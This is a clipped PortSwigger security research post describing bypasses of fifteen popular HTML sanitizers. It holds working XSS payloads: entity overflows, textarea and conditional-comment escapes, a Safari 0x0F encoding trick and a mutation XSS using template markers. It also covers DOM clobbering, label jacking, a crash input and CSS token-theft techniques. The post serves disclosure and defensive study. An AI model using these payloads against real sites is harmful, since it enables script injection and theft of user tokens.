---
title: HyperText Mischief Language
source: https://portswigger.net/research/hypertext-mischief-language
source_host: portswigger.net
clip_date: 2026-12-06T05:00:36+08:00
trace_id: 9876fa23-e10f-4b7f-a294-add9ebc6ac73
content_hash: 3148ed3cb5f4dbcc547f4810a33c0d64ec486b0293d850d916bc48b8bd71b5ba
status: synced
tags:
  - 漏洞分析
  - 风控对抗
series: null
feed_source: PortSwigger Research
ai_summary: 攻击 15 个主流 HTML sanitizer，发现多种绕过手法：从 DOM clobbering 到实体溢出、注释/textarea 逃逸、Safari 解析怪癖以及利用新 HTML 特性的 mutation XSS。
ai_summary_style: key-points
images_status:
  total: 1
  succeeded: 1
  failed_urls: []
notion_page_id: 42d75244-d011-818f-9cba-fb2bf1ae8e6f
ioc:
  cves: []
  cwes: []
  hashes:
    - a258782afcad518aca1a7659de5e1f77
  domains: []
  tools: []
  techniques: []
---

> 💡 **AI 总结（key-points）**
>
> 攻击 15 个主流 HTML sanitizer，发现多种绕过手法：从 DOM clobbering 到实体溢出、注释/textarea 逃逸、Safari 解析怪癖以及利用新 HTML 特性的 mutation XSS。
> 
> - **目标库：** 测试了 DOMPurify、sanitize-html、js-xss、rehype-sanitize、htmlpurifier、symfony、OWASP java-html-sanitizer、AntiSamy、jsoup、HtmlSanitizer、bleach、nh3、ammonia、Loofah、sanitize 等 15 个流行库，多数受影响但整体比 SVG sanitizer 更健壮。
> - **DOM 覆盖：** symfony、AntiSamy、Loofah 允许 img/form 的 name 属性，`<img name=getElementById>` 可直接覆盖原生方法导致宿主 JS 崩溃；配合锚点格式化元素重建，单链即可构造 x.y 两级 collection。
> - **实体溢出：** OWASP、AntiSamy、HtmlSanitizer 用整数存码点，`&#x10000000000000061;` 截断后变 "abc"；超大值（`&#xfffffffffffffffff;`）使 AntiSamy 抛异常中止整个扫描。
> - **解析歧义：** AntiSamy 把空 textarea 序列化成自闭合 `<textarea/>`，可吞并后续内容；保留注释时，`processCommentNode()` 删 `[if IE]` 产生 `---!>`，浏览器按 `--!>` 提前闭合注释导致 XSS。
> - **Safari 与 mutation XSS：** Loofah HTML5 借助 `0x0F`（Safari 视为 `/`）让 encoding 对清洗器和浏览器含义不同；新特性 `<template for>` 结合 MathML/SVG 内的 `<?marker?>` 可把 style 中的文本流注入为真实标签触发 onerror。

![Mischievous HTML character with devil horns breaking through a sanitizer filter](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/827a4e95a4567e25.png)

## Hacking HTML sanitizers

In this post, I'll show you how I attacked fifteen popular HTML sanitizers. We'll start by [clobbering](https://portswigger.net/web-security/dom-based/dom-clobbering) native DOM functions, then overflow HTML entities until a sanitizer falls over. I'll then show you how to escape comments and textareas, abuse a Safari parsing quirk, and finish with a mutation [XSS](https://portswigger.net/web-security/cross-site-scripting) that uses a brand new HTML feature.

After exploring SVG sanitizers in [Scalable Vector Grief](https://portswigger.net/research/scalable-vector-grief) , I thought I'd turn my attention to HTML. This proved a much tougher nut to crack, probably because HTML sanitizers get more attention and are far more widely used. Still, they didn't all come out unscathed.

## The targets

I found the most popular HTML sanitizers I could and began testing:

| Library |
| --- |
| [https://github.com/cure53/DOMPurify](https://github.com/cure53/DOMPurify) |
| [https://github.com/apostrophecms/sanitize-html](https://github.com/apostrophecms/sanitize-html) |
| [https://github.com/leizongmin/js-xss](https://github.com/leizongmin/js-xss) |
| [https://github.com/rehypejs/rehype-sanitize](https://github.com/rehypejs/rehype-sanitize) |
| [https://github.com/ezyang/htmlpurifier](https://github.com/ezyang/htmlpurifier) |
| [https://github.com/symfony/html-sanitizer](https://github.com/symfony/html-sanitizer) |
| [https://github.com/OWASP/java-html-sanitizer](https://github.com/OWASP/java-html-sanitizer) |
| [https://github.com/nahsra/antisamy](https://github.com/nahsra/antisamy) |
| [https://github.com/jhy/jsoup](https://github.com/jhy/jsoup) |
| [https://github.com/mganss/HtmlSanitizer](https://github.com/mganss/HtmlSanitizer) |
| [https://github.com/mozilla/bleach](https://github.com/mozilla/bleach) |
| [https://github.com/messense/nh3](https://github.com/messense/nh3) |
| [https://github.com/rust-ammonia/ammonia](https://github.com/rust-ammonia/ammonia) |
| [https://github.com/flavorjones/loofah](https://github.com/flavorjones/loofah) |
| [https://github.com/rgrove/sanitize](https://github.com/rgrove/sanitize) |

## Warming up: clobbering native functions

Libraries affected: symfony/html-sanitizer, nahsra/antisamy, flavorjones/loofah (including loofah-html5)

A sanitizer's job isn't just to stop script execution. If the sanitized output lives inside a bigger application, such as a webmail client or a forum, it also needs to stop that content from breaking the page around it. [DOM clobbering](https://portswigger.net/web-security/dom-based/dom-clobbering) is a great way to do exactly that.

Certain elements with a name attribute get exposed as properties of the document, and those properties take priority over the document's own methods. You can do this with embed, form, iframe, image, img and object. Name an image after a native function and the function is gone:

`<img name=getElementById>   <script>   console.log(document.getElementById)//img   </script>`

Symfony, AntiSamy, Loofah and Loofah HTML5 all allowed the name attribute on img and form elements, so this went straight through:

`In:  <img name=querySelector><img name=getElementById>   Out: <img name=querySelector><img name=getElementById>      In:  <form name=querySelector><form name=getElementById>   Out: <form name=querySelector><form name=getElementById>   `

Once that output lands on the page, any code that calls `document.getElementById()` or `document.querySelector()` gets a form or an image instead and throws an exception. Two tiny tags and the host application's JavaScript is broken.

## Forming a collection with one link

Classic two-level clobbering like x.y normally needs two elements that share an id, so that window.x becomes an HTMLCollection you can then index by name. It turns out you only need one if you can get the parser to make the second for you:

`<p><a name=y id=x href="javascript:alert(1)">First</p>Second <script>   alert(x.y)//javascript:alert(1)   </script>   `

The anchor is a formatting element. When the `</p>` closes the paragraph while the anchor is still open, the parser remembers it, and when it reaches the text "Second" it reconstructs it, cloning every attribute. Here's the DOM you end up with

`<p><a name="y" id="x" href="javascript:alert(1)">First</a></p><a name="y" id="x" href="javascript:alert(1)">Second   <script>   alert(x.y)   </script></a>   `

There are now two elements with an id of x, so x is a collection, x.y returns the anchor named y, and because anchors stringify to their href, the alert shows the URL you supplied. One link, one collection.

## Label jacking

Library affected: HTMLSanitizer

This one is simple but effective. The sanitizer allowed the for attribute on labels:

`In:  <label for=x>Click me</label>   Out: <label for=x>Click me</label>`

A label doesn't care where its target lives, so it can point at an element outside the sanitized content. Imagine the host page contains this:

`<button id=x onclick="alert('Called from sanitized HTML')">Test</button>`

Clicking the label in the sanitized content clicks the application's button for you. Your untrusted HTML can now trigger whatever actions the host page exposes, while looking like anything you want.

## Entity overflows

Libraries affected: OWASP/java-html-sanitizer, nahsra/antisamy, mganss/HtmlSanitizer

As I was testing the various libraries, I wondered if it would be possible to overflow HTML entities. It was:

`In:  &#x10000000000000061;&#x10000000000000062;&#x10000000000000063;   Out: abc`

The hex value is too big for the integer the sanitizer stores it in, so the top bit falls off and what's left is 0x61, the letter a. A browser, on the other hand, follows the spec and turns any code point above the Unicode range into the replacement character. That means the sanitizer and the browser disagree about what the input says, and anything that inspects the raw input, such as a WAF or a blocklist, sees nothing but harmless-looking entities.

### Crashing AntiSamy

Library affected: nahsra/antisamy

If you push the overflow a little further, AntiSamy gives up entirely:

```
In:  &#xfffffffffffffffff;
Out: exit 1: org.owasp.validator.html.ScanException: java.lang.IllegalArgumentException: Not a valid Unicode code point: 0xFFFFFFFF
```

The value wraps to -1, the code point check throws, and the whole scan is aborted. One entity is enough to stop any document containing it from being sanitized.

## AntiSamy's dangling textarea

Library affected: nahsra/antisamy

AntiSamy serializes an empty textarea as an XML-style self-closing tag:

```
In:  <textarea></textarea>
Out: <textarea/>
```

HTML doesn't have self-closing tags for normal elements. The browser ignores the slash and opens a textarea, and because textarea content is parsed as text, it swallows everything after it until it sees a closing `</textarea>`. On its own that just eats the rest of the page, but combine it with any other injection on the page that a sanitizer would consider safe, such as:

`<img title="</textarea><img src onerror=alert(1)>">`

The sanitizer sees an image with a perfectly harmless title. The browser sees a textarea that ends halfway through that title, followed by a brand new img tag with an onerror handler.

## AntiSamy and the conditional comment

Library affected: nahsra/antisamy (requires preserveComments)

This one needs a non-default setting, but it's my favourite AntiSamy bug because the sanitizer creates the vulnerability itself. With comments preserved:

`<directive name="preserveComments" value="true" />`

This input:

`<div><!-- --[if IE]-!><img src=x onerror=alert(1)> --></div>`

Comes out as:

`<div><!-- ---!><img src=x onerror=alert(1)> --></div>`

AntiSamy uses NekoHTML, which parses everything between `<!--` and `-->` as a single comment. The -!> sequence, with a single dash, doesn't close a comment, so the comment data is `--[if IE]-!><img src=x onerror=alert(1)>`. The img tag only exists as text inside the comment, so it never goes anywhere near AntiSamy's attribute validation.

Then AntiSamy tries to be helpful. Its `processCommentNode()` strips IE conditional directives like `[if IE]`, and removing that from the middle of the data glues the dashes together: `--[if IE]-!>` becomes `---!>`. The serializer then checks the comment for `-->`, doesn't find it, and writes everything out raw.

When the browser parses the output, it hits `---!>` and follows the HTML spec: `--` enters the comment end state, the third dash keeps it there, `!` moves to the comment end bang state, and `>` closes the comment. Everything after it, including the unsanitized img, is live HTML.

The root cause is twofold: the serializer only looks for `-->` when HTML also recognises `--!>` as a comment close, and `processCommentNode()` modifies comment data without checking whether it has just created a new way out.

## Loofah HTML5 and Safari's mystery slash

Library affected: flavorjones/loofah (HTML5 mode)

This vulnerability uses `<math>`, `<svg>` and `<annotation-xml>` to make Loofah parse in XML mode while the browser parses in HTML mode. An annotation-xml element with an encoding of text/html is an HTML integration point, which means its contents are parsed as HTML rather than foreign content. So the whole bypass comes down to making the encoding attribute mean text/html to the browser but not to the sanitizer.

The trick is the character `0x0F`, which Safari treats as a forward slash:

`<math><svg><annotation-xml encoding=text&#x0f;html>   <textarea>   <a style="font-family:'</textarea><script>alert(1)</script>';"></a>   </textarea></annotation-xml></svg></math>`

Loofah decodes the entity, sees an encoding of text\\x0Fhtml, which isn't text/html, and treats everything inside as foreign content. In that world the textarea is just an element and the </textarea><script> is just text inside a style attribute, so it outputs everything untouched with 0x0F in place of the entity:

```html
<math><svg><annotation-xml encoding="text$CHRhtml"><textarea><a style="font-family:'</textarea><script>alert(1)</script>';">
</a></textarea></annotation-xml></svg></math>
```

Here `$CHR` stands for the raw `0x0F` character. Safari reads the encoding as text/html, switches to HTML parsing, and now the textarea really is a textarea. It closes at the `</textarea>` inside the style attribute and the script that follows executes. This only works in Safari.

You can do the same thing with plus too:

```html
 <math><svg><annotation-xml encoding="application/xhtml&#x0b;xml"><textarea><a style="font-family:'</textarea><img src onerror=alert(1)>';">
</a></textarea></annotation-xml></svg></math>
```

I found both issues with Shazzer:

[Characters that act as forward slash in encoding attribute](https://shazzer.co.uk/vectors/6ae4a639549fb18e0d00f090)

[Characters that act as plus in encoding attribute](https://shazzer.co.uk/vectors/6af43dfc5af941b4399ffaab)

You can see all the vectors used in the [Shazzer collection.](https://shazzer.co.uk/collections/6b10284ff9cf680a16301c2a)

## Paste-based exfiltration with contenteditable

Libraries affected: loofah, mganss/htmlsanitizer

The sanitizers allowed the contenteditable attribute:

```javascript
In:  <div contenteditable=true>Paste in here</div>
Out: <div contenteditable=true>Paste in here</div>
```

That doesn't sound dangerous, but an editable region inside a trusted page is a great place to land a paste-based attack. In Firefox, you can get a user to paste CSS into the editable element and use it to steal hex-based tokens from the page.

To exploit this issue I created a tool called [Frag](https://github.com/hackvertor/frag) , this tool lets you exfiltrate tokens using the technique described in " [Alex's Smashing the token limit](https://portswigger.net/research/smashing-the-token-limit) " post.

Example token:

`<a href="https://example.com/m/callback/email?token=045bc16d7516c283a016bb11351e7d2e5911fda4&amp;operation=login&amp;state=medium&amp;rememberMe=false"></a>`

When you paste the CSS into the contenteditable area. The CSS leaks the first three and last three hex characters of the token, then every three-character hex sequence that appears somewhere in it. Frag stitches the token back together by walking overlapping three-character windows from the start to the end. If you want to know more about how this works, check out [CSS: the bomb inside your inbox](https://portswigger.net/research/css-the-bomb-inside-your-inbox) and [Smashing the token limit](https://portswigger.net/research/smashing-the-token-limit) .

You can try it yourself:

1\. Clone [https://github.com/hackvertor/frag](https://github.com/hackvertor/frag)

2\. Run npm install

3\. Run npm start

4\. Visit localhost:3000 in Firefox

5\. Configure a selector to match a token

6\. Click the "Copy as HTML for test" button

7\. Paste into the test area provided by Frag.

8\. Frag should show your exfiltrated token on paste.

This can be adapted to steal any hex-based token or even alphanumeric ones too. In a real attack, the victim would paste the CSS into the target site and the exfiltration server would sit on an external domain.

## Bonus: attr() exfiltration in Safari beta

Back in April 2025 [Slonser discovered](https://x.com/slonser_/status/1912060415296835961) you could use `attr()` function in CSS to steal data in Chrome. While I was playing with CSS, I noticed that Safari beta lets you use `attr()` inside `-webkit-image-set()` function:

```
<div data-image="a258782afcad518aca1a7659de5e1f77" style="width:100px; height:100px; background-image: -webkit-image-set(attr(data-image))"></div>
```

The attribute value is used as an image URL and Safari makes the request, so CSS can read an attribute and send it over the network without any selector brute force at all. `attr()` is supposed to be prevented from producing URLs for exactly this reason. This works in Safari technology preview Release 257 (WebKit 22627.1.8.19.1).

## Mutation XSS with marker processing instructions

To end this piece of research, here's a mutation XSS that uses a brand new HTML feature. Template elements can now be streamed into a location in the document that's been marked with a marker processing instruction: `<template for="x">` sends its contents to wherever `<?marker name="x"?>` lives.

So what happens if that marker lives inside MathML or SVG?

```html
<div><math><?marker name="x"?></math></div><template for="x"><style><img src onerror=alert(1)></style></template>
<div><svg><?marker name="x"?></svg></div><template for="x"><style><img src onerror=alert(1)></style></template>
```

Inside the template, the parser is in HTML mode, where style contains raw text. As far as the sanitizer is concerned, the img is just some text inside a style element. But the content gets streamed into the marker inside math or svg, where style is not a raw text element. The img becomes a real tag, breaks out of foreign content, and the onerror fires.

## Wrapping up

I hope you enjoyed this post. HTML sanitizers are clearly in better shape than their SVG cousins, but as you've seen, there's still plenty of grief to be had between the sanitizer's parser and the browser's.

[Back to all articles](https://portswigger.net/research/articles)
